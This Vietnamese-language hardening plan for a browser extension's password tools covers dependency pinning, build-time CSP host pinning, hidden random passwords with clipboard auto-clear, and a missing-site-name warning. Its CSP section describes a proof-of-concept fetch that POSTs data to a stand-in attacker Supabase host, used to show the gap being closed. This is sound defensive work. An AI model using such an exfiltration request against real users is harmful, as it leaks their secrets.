# SEC20 — Vá trước khi phát hành 2.4.0: SEC-20, SEC-21, SEC-22, SEC-23

> **Failing test:** `specs/SEC20-hardening-2.4.0.test.mjs` (≈ 10 s; cần Node ≥ 24.7).
> Từ rà soát `specs/SEC-REDTEAM-2026-12-23.md`. **Sir (2026-12-23):** "Lên plan FIX SEC-21-22-23 đi Writer, mình không muốn
> dự án đầu tiên bị dính bug này." Writer gộp thêm SEC-20 phương án (a) vì nó phải xong trước khi thuật toán đóng băng và không
> đụng thuật toán. Bản vẫn là **2.4.0** (chưa phát hành). Không quyền mới, không migration.

| Phần | Ca | Việc | Rủi ro |
|---|---|---|---|
| A | SEC-21 | Ghim đúng `@noble/hashes` 2.5.1 + Dependabot `cooldown` + thêm kiểm chéo Argon2id ngẫu nhiên | Thấp — gói build không đổi |
| B | SEC-22 | CSP `connect-src` ghim đúng host project Supabase **lúc build** | Vừa — sai là mất đồng bộ; đã PoC |
| C | SEC-23 | Mật khẩu ngẫu nhiên **ẩn mặc định**; clipboard **tự xóa sau 60 giây** với nội dung bí mật | Thấp–vừa — xóa "mù" (xem C2) |
| D | SEC-20 | Cảnh báo "chưa có tên trang" rõ + hiện **trước** khi tạo + nút thêm tên trang | Thấp — chỉ giao diện |

---

## Phần A — SEC-21: thư viện mật mã

**Quyết định (Writer):** **giữ 2.5.1**, không lùi về 2.4.0. Ghi chú phát hành: 2.5.0 "Fix many minor issues, reported by
Anthropic and GLM Openvuln (nothing high-severity)", 2.5.1 sửa blake2 / blake3; lùi lại là bỏ các bản sửa đó. Đổi lại, 2.5.0
viết lại vòng lặp blake2b (thứ Argon2id dùng) để nhanh hơn → harness thêm kiểm chéo ngẫu nhiên với Argon2id gốc của Node ở
**mỗi lần chạy CI**.

1. `package.json`: `"@noble/hashes": "2.5.1"` (bỏ `^`) → `npm install` để lock ghi lại chuỗi khai báo (bản cài không đổi).
2. `.github/dependabot.yml` — thêm `cooldown` (PR nâng cấp **phiên bản** chỉ mở khi bản phát hành đã đủ tuổi; cập nhật **bảo
   mật** không bị trễ — theo tài liệu GitHub):

   ```yaml
     - package-ecosystem: npm
       …
       cooldown:
         default-days: 7
         semver-major-days: 30
     - package-ecosystem: github-actions
       …
       cooldown:
         default-days: 7
   ```

   (`github-actions` chỉ hỗ trợ `default-days`.) Giữ nguyên mọi khóa đang có.

## Phần B — SEC-22: ghim host Supabase trong CSP lúc build

**PoC của Writer (2026-12-23, Chromium, `dist/` thật):** với CSP hiện tại, `fetch('https://attacker-project.supabase.co/…',
{ method: 'POST', body })` từ **trang extension** và từ **service worker** đều **không** bị CSP chặn (request đi ra); sửa tay
`connect-src` thành đúng một host thì cả hai ngữ cảnh báo `securitypolicyviolation`. → Chỉ cần ghim **CSP**;
`host_permissions` **giữ nguyên** `https://*.supabase.co/*` (Supabase mở CORS nên quyền host không phải thứ chặn; và không đổi
quyền = chắc chắn không làm Chrome tạm tắt extension khi cập nhật).

**Bẫy đã gặp trong PoC:** host mẫu của `.env.example` (`YOUR_PROJECT_REF`, có dấu `_`) **không hợp lệ trong ngữ pháp CSP** →
trình duyệt bỏ cả nguồn đó → chặn luôn host của chính mình. Vì vậy chỉ ghim khi host hợp lệ; không thì giữ wildcard.

### B1. `build/pinSupabaseCsp.ts` (mới, thuần, **không import**)

```ts
export const SUPABASE_CSP_WILDCARD = 'https://*.supabase.co'
/** 'https://<ref>.supabase.co' khi URL là https + đúng MỘT nhãn hợp lệ trước `.supabase.co`; còn lại → null. */
export function supabaseCspSource(url: string | null | undefined): string | null
export function pinSupabaseCsp<T extends { content_security_policy?: { extension_pages?: string } }>(
  manifest: T,
  url: string | null | undefined,
): { manifest: T; pinned: boolean; source: string | null }
```

- `supabaseCspSource`: `trim` → `new URL` (lỗi → `null`) → giao thức phải `https:` → không có cổng, không có user / mật khẩu →
  `hostname` chữ thường khớp `^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.supabase\.co$` → trả `https://<hostname>` (bỏ đường dẫn).
  Mọi trường hợp khác (`http:`, có cổng, `a.b.supabase.co`, `x.supabase.co.evil.example`, host có `_`, rỗng) → `null`.
- `pinSupabaseCsp`: **không sửa** `manifest` truyền vào (trả bản sao sâu). `source` khác `null` **và** `extension_pages` có
  chuỗi wildcard → thay **mọi** lần xuất hiện của `https://*.supabase.co` trong `extension_pages` bằng `source`,
  `pinned: true`. Ngược lại trả bản sao y nguyên, `pinned: false`. Không đụng `host_permissions` hay khóa nào khác.

### B2. `vite.config.ts`

Chuyển sang dạng hàm `defineConfig(({ mode }) => …)`; `loadEnv(mode, process.cwd(), 'VITE_')` → `pinSupabaseCsp(manifest,
env.VITE_SUPABASE_URL)` → truyền **manifest đã ghim** cho `crx({ manifest: … })`. In đúng một dòng khi build:

- ghim được: `[bbqone] CSP connect-src ghim: https://<ref>.supabase.co`
- không: `console.warn` `[bbqone] CSP connect-src GIỮ https://*.supabase.co — VITE_SUPABASE_URL trống hoặc không phải host
  supabase.co hợp lệ`

`tsconfig.node.json` › `include` thêm `"build/pinSupabaseCsp.ts"`. **`public/manifest.json` giữ nguyên wildcard** (nguồn; mọi
test đang so chuỗi CSP ở đó không đổi). CI build bằng `.env.example` → giữ wildcard (đúng mong đợi).

## Phần C — SEC-23

### C1. Mật khẩu ngẫu nhiên ẩn mặc định

`tools/RandomPasswordPanel.vue`: `const showPassword = ref(false)` (đang `true`). Mở mục vẫn tạo sẵn; ô `randpw-output` là
`type="password"` cho tới khi bấm 👁; **Sao chép chạy được khi đang ẩn**; mỗi lần mở lại chế độ là ẩn lại. Dòng độ mạnh vẫn
hiện. (A4 spec ghi "hiện sẵn" — đổi có chủ đích.)

### C2. Clipboard tự xóa sau 60 giây (chỉ nội dung bí mật của mục Mật khẩu & mã hóa)

**Giới hạn phải biết (ghi vào tài liệu + chữ trên giao diện):** extension không có quyền *đọc* clipboard (thêm
`clipboardRead` sẽ hiện cảnh báo quyền và làm Chrome tạm tắt extension) → việc xóa là **"mù"**: sau 60 giây clipboard bị ghi đè
bằng một dấu cách **dù lúc đó nó đang chứa gì**. Và Windows **Clipboard History (Win+V)** vẫn giữ bản đã chép — extension không
xóa được.

- `src/services/clipboardClear.service.ts` (mới):

  ```ts
  export const CLIPBOARD_CLEAR_ALARM = 'bbqone-clipboard-clear'
  export const CLIPBOARD_CLEAR_DELAY_MINUTES = 1
  export const CLIPBOARD_CLEAR_MESSAGE = 'schedule-clipboard-clear'
  export function isScheduleClipboardClearMessage(msg: unknown): boolean     // { type: CLIPBOARD_CLEAR_MESSAGE }
  export async function scheduleClipboardClear(): Promise<void>              // service worker: chrome.alarms.create(ALARM, { delayInMinutes: 1 })
  export async function requestClipboardClear(): Promise<void>               // trang: chrome.runtime.sendMessage({ type }); nuốt lỗi
  ```

  Tạo lại alarm cùng tên = đặt lại 60 giây (chép lần hai thì tính lại từ đầu). Không truyền, không lưu nội dung đã chép.
- `src/utils/clipboard.ts`: thêm `export async function copySecretToClipboard(text: string): Promise<boolean>` = gọi
  `copyTextToClipboard`; thành công → `void requestClipboardClear()`; trả kết quả chép. `copyTextToClipboard` giữ nguyên.
- `src/background.ts`: trong `chrome.runtime.onMessage` thêm nhánh `isScheduleClipboardClearMessage(msg)` →
  `await scheduleClipboardClear()` → `sendResponse({ ok: true })` (đặt **trước** nhánh "Unknown message type"); trong
  `chrome.alarms.onAlarm` thêm nhánh `alarm.name === CLIPBOARD_CLEAR_ALARM` → `void copyViaOffscreen(' ')` rồi `return`.
- Dùng `copySecretToClipboard` cho: mật khẩu ngẫu nhiên (`RandomPasswordPanel`), mật khẩu đã tạo (`SitePasswordPanel`),
  **mật khẩu** mã hóa và **văn bản đã giải mã** (`AesTool`). Chuỗi **đã mã hóa** (kết quả chế độ Mã hóa) vẫn dùng
  `copyTextToClipboard` (không phải bí mật). Các nút chép khác của app không đổi.
- Sau khi chép bí mật thành công: cạnh nhãn "Đã chép" hiện `crypto.clipboardClears` (`role="status"`), cùng thời gian hiện với
  nhãn "Đã chép".
- i18n: `crypto.clipboardClears` — en "Clipboard clears itself in 60 seconds." · vi "Clipboard tự xóa sau 60 giây."

## Phần D — SEC-20 (a): cảnh báo "chưa có tên trang"

`tools/SitePasswordPanel.vue`, khi tên trang (đã chuẩn hóa) **rỗng**:

- Hiện **ngay** (không đợi có kết quả) một khối `id="sitepw-no-site"` `role="note"` kiểu cảnh báo — icon `alert` + màu cảnh báo
  dùng token có sẵn (như dòng mật khẩu gốc yếu) — nội dung `sitepw.noSiteHint`, kèm nút chữ `id="sitepw-add-site"`
  (`type="button"`, nhãn `sitepw.addSite`): mở khối nâng cao rồi focus `#sitepw-site`.
- Gõ tên trang → khối biến mất. Dòng nhắc cũ nằm trong phần tóm tắt sau khi tạo: bỏ (đã có khối trên).
- i18n: `sitepw.noSiteHint` đổi thành — en "No site name: this master password gives the same password everywhere. Use it for
  one site only, add a site name, or use Random for a different password per site." · vi "Chưa có tên trang: mật khẩu gốc
  này sẽ ra cùng một mật khẩu ở mọi nơi. Chỉ dùng cho một trang, thêm tên trang, hoặc dùng Ngẫu nhiên để mỗi trang một mật
  khẩu." Thêm `sitepw.addSite` — "Add a site name" / "Thêm tên trang".
- Vẫn vừa 744 × 541 không cuộn ở **mọi** trạng thái, en + vi — kể cả: khối nâng cao mở + tên trang trống (cảnh báo còn hiện)
  + đã có kết quả + dòng "khác mặc định".

## Tài liệu (cùng commit với phần tương ứng)

- `SECURITY.md`: mục CSP — bản build ghim `connect-src` vào đúng host project (B); mục Mật khẩu ngẫu nhiên / Công cụ — ẩn mặc
  định, clipboard tự xóa 60 giây **mù**, không xóa được Clipboard History (C); mục phụ thuộc — ghim 2.5.1 + cooldown (A).
- `docs/DEPLOY-2.4.0.md` mục 2: thêm một dòng kiểm — log build phải có `CSP connect-src ghim: https://…` và
  `dist/manifest.json` › `connect-src` là **đúng host project**, không còn `*.supabase.co`.
- `docs/CHROME-STORE-PERMISSIONS.md` mục CSP + `clipboardWrite`: một câu mỗi chỗ (bản phát hành ghim host; clipboard tự xóa sau
  60 giây với mật khẩu). `docs/privacy-policy.html` đoạn "Password and encryption tools.": đổi câu về clipboard cho đúng
  (tự xóa sau khoảng một phút; lịch sử clipboard của hệ điều hành không xóa được). README: 1–2 dòng trong "What changed in
  2.4.0". Không đổi cấu trúc các file, không đổi số phiên bản.
- `specs/redteam/seed.json`: thêm `"bbqone_welcome_seen": true` (kịch bản PoC hồi quy vấp màn chào từ 2.4.0).

## KHÔNG được đổi

`utils/sitePassword.ts`, `utils/textCrypto.ts`, `utils/randomPassword.ts` (thuật toán); `public/manifest.json`; quyền /
`host_permissions`; `copyTextToClipboard` và các nơi đang gọi nó ngoài mục Mật khẩu & mã hóa.

## Test

| Ca | Kiểm |
|---|---|
| SEC20.1 | `package.json` khai đúng `2.5.1` (không `^` / `~`), lock cài đúng 2.5.1 |
| SEC20.2 | `dependabot.yml`: npm có `cooldown` (`default-days: 7`, `semver-major-days: 30`), github-actions có `default-days: 7`; khóa cũ còn |
| SEC20.3 | Kiểm chéo: 3 đầu vào ngẫu nhiên (mật khẩu 1…200 byte, salt 32 byte, ra 32 / 64 byte) — `@noble/hashes` = Argon2id gốc của Node |
| SEC20.4 | `supabaseCspSource`: 12 ca (ref thật, hoa / thường, có đường dẫn, mẫu `.env.example`, `http`, cổng, 2 nhãn, miền giả, rỗng…) |
| SEC20.5 | `pinSupabaseCsp`: chỉ `connect-src` đổi, `host_permissions` y nguyên, không sửa đối tượng vào, không ghim khi host không hợp lệ |
| SEC20.6 | `vite.config.ts` dùng `loadEnv` + `pinSupabaseCsp` + truyền manifest đã ghim cho `crx`; `tsconfig.node.json` include; `public/manifest.json` còn wildcard |
| SEC20.7 | `RandomPasswordPanel`: `showPassword` mặc định `false` |
| SEC20.8 | `clipboardClear.service`: hằng số; `scheduleClipboardClear` tạo alarm 1 phút; `isSchedule…`; `requestClipboardClear` gửi message + nuốt lỗi (chạy thật với `chrome` giả) |
| SEC20.9 | `clipboard.ts` có `copySecretToClipboard`; `background.ts` có 2 nhánh; 3 panel dùng `copySecretToClipboard` cho bí mật, chuỗi đã mã hóa vẫn `copyTextToClipboard`; i18n `crypto.clipboardClears` |
| SEC20.10 | `SitePasswordPanel`: khối `sitepw-no-site` (`role="note"`) không phụ thuộc việc đã có kết quả; nút `sitepw-add-site`; i18n mới |
| SEC20.11 | `specs/redteam/seed.json` có `bbqone_welcome_seen: true`; `DEPLOY-2.4.0.md` có dòng kiểm CSP ghim |

## Nghiệm thu

Test GREEN · **mọi** harness PASS · `vue-tsc` sạch · `npm audit --omit=dev` 0 · `npm audit --audit-level=high` thoát 0 ·
`npm run build` với `.env.example` → log **GIỮ** wildcard, build OK.

**Chromium (Writer):** (B) build với `VITE_SUPABASE_URL=https://abcdefghijklmnopqrst.supabase.co` → `dist` CSP ghim; từ trang
và service worker: `fetch` tới `attacker-project.supabase.co` bị CSP chặn, tới host đã ghim thì không; app chạy bình thường.
(C) mở mục → mật khẩu ẩn; Sao chép → clipboard đúng chuỗi + dòng "tự xóa sau 60 giây" + alarm `bbqone-clipboard-clear` có
trong `chrome.alarms`; kích alarm → clipboard còn một dấu cách; chép chuỗi **đã mã hóa** → không có alarm. (D) chế độ Từ mật
khẩu gốc: cảnh báo hiện ngay, bấm "Thêm tên trang" → khối mở, focus ô trang, gõ tên → cảnh báo mất; không tràn khung. Chạy lại
toàn bộ kịch bản A4 / A5 / X / blind / PoC red team.
